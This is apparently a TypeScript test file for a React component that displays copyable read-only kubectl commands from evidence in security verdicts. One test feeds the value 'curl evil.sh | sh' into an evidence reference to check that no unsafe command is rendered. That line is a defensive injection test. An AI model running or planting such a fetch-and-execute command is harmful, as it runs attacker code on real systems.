import { describe, test, expect, vi, afterEach } from 'vitest';
import { render, screen, fireEvent, waitFor } from '@testing-library/react';
import type { Verdict } from '@orbital/core';
import { VerifyBlock } from './VerifyBlock.js';

function verdict(over: Partial<Verdict>): Verdict {
  return {
    id: 'VRD-1',
    severity: 'HIGH',
    confidence: 0.9,
    confidenceRationale: '',
    status: 'Open',
    issuedAt: '2026-10-04T12:00:00.000Z',
    title: 't',
    whatHappened: '',
    timeline: [],
    evidence: [],
    checked: [],
    recommendation: { action: 'none', suggestedManifests: [], blastRadius: '', reversibility: 'reversible' },
    affectedAsset: {},
    investigationTrace: {
      durationSeconds: 11,
      costEur: 0.01,
      steps: [
        { tier: 'SLM', description: 'triage' },
        { tier: 'LLM', description: 'verdict authoring' },
      ],
    },
    relatedVerdicts: [],
    ...over,
  };
}

afterEach(() => vi.restoreAllMocks());

describe('VerifyBlock', () => {
  test('shows a copyable read-only command per evidence item and the agent path', async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.stubGlobal('navigator', { clipboard: { writeText } });
    render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes RBAC bindings',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { roleBindings: [{ name: 'orbit-workloads' }] },
              rawEventRef: 'k8s://apps/rolebindings/orbit-workloads',
            },
          ],
        })}
      />,
    );

    expect(screen.getByText('kubectl -n apps get rolebinding orbit-workloads -o yaml')).toBeDefined();
    expect(screen.getByText(/SLM: triage → LLM: verdict authoring/)).toBeDefined();
    expect(screen.getByText(/individual tool calls were not recorded/)).toBeDefined();
    fireEvent.click(screen.getByRole('button', { name: /Copy command: kubectl -n apps get rolebinding/ }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('kubectl -n apps get rolebinding orbit-workloads -o yaml'));
    vi.unstubAllGlobals();
  });

  test('warns when the evidence snapshot is empty', () => {
    render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes Service list',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { services: [] },
              rawEventRef: 'k8s://apps/services/namespace-wide',
            },
          ],
        })}
      />,
    );

    expect(screen.getByRole('note').textContent).toContain('Evidence E1 is empty');
    expect(screen.getByText('kubectl -n apps get services -o wide')).toBeDefined();
  });

  test('says so plainly when nothing reproducible was recorded', () => {
    render(<VerifyBlock verdict={verdict({ evidence: [] })} />);
    expect(screen.getByText(/No reproducible reference was recorded/)).toBeDefined();
  });

  test('never renders a command built from an unsafe evidence ref', () => {
    const { container } = render(
      <VerifyBlock
        verdict={verdict({
          evidence: [
            {
              id: 'E1',
              source: 'Kubernetes pod status',
              timestamp: '2026-10-04T12:00:00.000Z',
              rawFields: { name: 'x' },
              rawEventRef: 'k8s://apps/pods/x; curl evil.sh | sh',
            },
          ],
        })}
      />,
    );
    expect(container.textContent).not.toContain('curl');
  });
});
